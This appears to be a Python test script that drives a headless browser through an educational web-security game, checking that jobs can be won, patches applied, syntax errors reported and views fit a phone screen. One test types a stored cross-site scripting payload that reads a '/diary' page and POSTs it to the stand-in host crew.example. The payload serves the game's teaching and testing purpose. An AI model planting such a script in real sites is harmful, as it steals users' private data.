"""Plays the finished game in one headless browser, with real mouse and keyboard input.
Usage: python tests/ui.py        (run python build.py first)"""
import json, pathlib, sys, time

here = pathlib.Path(__file__).parent
from drive import Drive

d = Drive((here.parent / "heist-school.html").as_uri(), reduced=True, limit=58)
bad = []


def check(ok, name):
    if not ok: bad.append(name); print("  x", name, flush=True)


def fresh(): d.js("save = fresh(); save.open = true; save.sfx = false; Sound.sfx = false; showSchool(); true")
def set_code(where, code): d.js(f"(() => {{ const t = document.querySelector('{where} textarea'); t.value = {code}; t.dispatchEvent(new Event('input')); }})()")


try:
    # Job 1 from the front door, by hand
    fresh(); d.press("Start the first"); d.press("Go on"); d.press("Skip")
    d.wait("document.querySelector('.chrome input')?.value.endsWith('.example/')"); time.sleep(0.4)
    d.click(95, 357); d.wait("document.querySelector('.chrome input').value.endsWith('/staff')"); time.sleep(0.4)
    d.click(200, 348); d.type("gulls-are-thieves"); d.key("Enter")
    d.wait("!!document.querySelector('.caught')"); d.press("Lock up behind"); d.press("Skip")
    check(d.js("rec('01').won && rec('01').heistGrade === 'A' && !rec('01').bonus"), "job 1 is won by hand")

    # Job 8: a posted script runs in Mr Pinch's browser and lands in the drop box
    fresh(); d.js("showHeist(JOBS[7]); true"); d.wait("document.querySelector('.chrome input')?.value.endsWith('.example/')"); time.sleep(0.4)
    d.click(160, 475); d.type("<script>fetch('/diary').then(r => r.text()).then(t => fetch('https://crew.example/', { method: 'POST', body: t }))</script>")
    d.click(80, 555); time.sleep(0.5); d.press("Ring the bell"); d.wait("!!document.querySelector('.caught')")
    check(d.js("rec('08').bonus"), "job 8 extra credit through the camera")

    # Every job: opens, takes the reference patch, serves everyone, gives marks
    for i in range(12):
        fresh()
        d.js(f"showHeist(JOBS[{i}]); true"); d.wait("document.querySelector('.chrome input')?.value.includes('pelican.example')")
        for tab in range(d.js("document.querySelectorAll('.tabs button').length")): d.js(f"document.querySelectorAll('.tabs button')[{tab}].click()")
        d.js(f"showPatch(JOBS[{i}]); true")
        set_code(".editor", f"JOB_CODE[JOBS[{i}].id].fix"); d.press("Open the doors"); d.wait(f"rec(JOBS[{i}].id).done", 12)
        d.press("Collect your marks"); d.press("Compare your code")
        check(d.js("document.querySelectorAll('.card').length === 1 && document.querySelectorAll('.compare').length === 2"), f"job {i + 1} marks")
    # A typing mistake is pointed out, on its line
    d.js("showPatch(JOBS[1]); true"); set_code(".editor", "'const a = 1;\\nconst = 2;'"); d.press("Open the doors")
    check("line 2" in d.js("document.querySelector('.problem').textContent"), "syntax error names its line")

    # Nothing is wider than a phone
    d.js("JOBS.forEach(j => Object.assign(rec(j.id), { done: true, won: true, heistGrade: 'A', patchGrade: 'B' })); true")
    d.call("Emulation.setDeviceMetricsOverride", width=375, height=800, deviceScaleFactor=1, mobile=False)
    for view in ("showSchool()", "showGuide()", "showDiploma()", "showMarks(JOBS[11])", "showPatch(JOBS[4])", "showTalk('x', ENDING, () => {}, 'y')"):
        d.js(view + "; true"); check(d.js("document.documentElement.scrollWidth <= innerWidth"), f"{view} fits a phone")
    d.js("Sound.setMusic(true); Sound.sfx = true; for (const s of ['card', 'bell', 'ok', 'bad', 'win']) Sound.play(s); true"); time.sleep(0.5); d.js("Sound.setMusic(false); true")
    check(not d.errors, f"script errors: {d.errors[:3]}")
finally:
    d.close()
print(f"FAILED: {len(bad)}" if bad else "All passed")
sys.exit(bool(bad))
